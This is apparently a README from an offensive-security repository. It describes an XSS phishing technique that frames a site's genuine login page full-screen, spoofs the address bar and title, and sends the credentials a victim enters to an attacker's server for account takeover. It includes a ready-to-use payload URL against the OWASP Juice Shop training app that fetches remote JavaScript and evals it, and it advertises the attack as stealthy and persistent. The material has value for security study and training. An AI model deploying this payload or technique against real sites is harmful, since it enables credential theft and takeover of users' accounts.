# [UNAUTHN] iframe Login

<p align="justify">This particularly devastating variant of XSS phishing loads the affected web application's login screen and hijacks its authentication logic. This is possible to achieve via (usually unauthenticated) XSS, if the affected web application's login page is <a href="https://github.com/lighthouseitsecurity/weaponizedXSS/tree/main/02_advanced/02_clickjacking/01_isCurrentPageFrameable">"frameable"</a> by the origin application (i.e. by itself).<p>

<p align="justify">To further increase the likelihood of successful exploitation, additional steps can be performed (where applicable) to make the attack appear as a completely legitimate request:<p>

* clear the cookie jar to remove any cookies from interfering with authentication
  * same for local/session storage
* remove cookie consent popup
* remove any HTML overlay (e.g. top layer screen darkening, typically related to cookie consent popup)
* change the address bar to match the login URI
* change the title of the current window to match the title of the login page
* full screen the iframe, with no border

<p align="justify">Overall, once the payload loads the login screen via the iframe as described, it looks exactly like the original login page (<b>NOTE</b>: no page cloning involved - the iframe loads the actual login page).<p>

<p align="justify">Upon successful user authentication, the payload obtains the user-provided username and password and exfiltrates them to the attacker's web server.<p>

<p align="justify">Once the attacker has obtained the stolen credentials, it is just a matter of navigating to the login page and authenticating with them.<br>
This results with gaining control over the target user's account, aka Account Take Over (ATO).<p>

<p align="justify">This attack serves as a good example why 2FA/MFA should be mandatory (<b>NOTE</b>: also bypassable, but out of scope here).<p>

The following chapters provide concrete examples for widely-used CMS-es:
* [Drupal](https://github.com/lighthouseitsecurity/weaponizedXSS/tree/main/03_3rdPartySoftware/01_CMS/01_Drupal/02_iframeLogin)
* [Joomla](https://github.com/lighthouseitsecurity/weaponizedXSS/tree/main/03_3rdPartySoftware/01_CMS/02_Joomla/02_iframeLogin)
* [WordPress](https://github.com/lighthouseitsecurity/weaponizedXSS/tree/main/03_3rdPartySoftware/01_CMS/03_WordPress/02_iframeLogin)

## Live Example

* *(live example - OWASP Juice Shop - DOM XSS)*

    https://preview.owasp-juice.shop/#/search?q=%3Cimg%20src%20onerror%3D%22fetch(%27%2F%2Fraw.githubusercontent.com%2Flighthouseitsecurity%2FweaponizedXSS%2Frefs%2Fheads%2Fmain%2F02_advanced%2F03_chainedAttacks%2F01_xssPhishing%2F01_iframeLogin%2FphishLoginLiveExample.js%27).then(r%3D%3Er.text().then(t%3D%3Eeval(t)))%3B%22%3E

    * **NOTES**:
        * test credentials:
            * username: `testing@juice-sh.op`
            * password: `IamUsedForTesting`
        * stealthy
        * persistent
            * exploit stays active:
                * upon failed login
                * upon logout (i.e. login ➔ logout)
            * exploit will remain active until either:
                * URI of current window (containing iframe) is changed
                * victim's web browsers cache is cleared
        * avoids excessive log spam
            * exploit exfiltrates credentials only upon successful authentication
        * open developer console for realtime monitoring
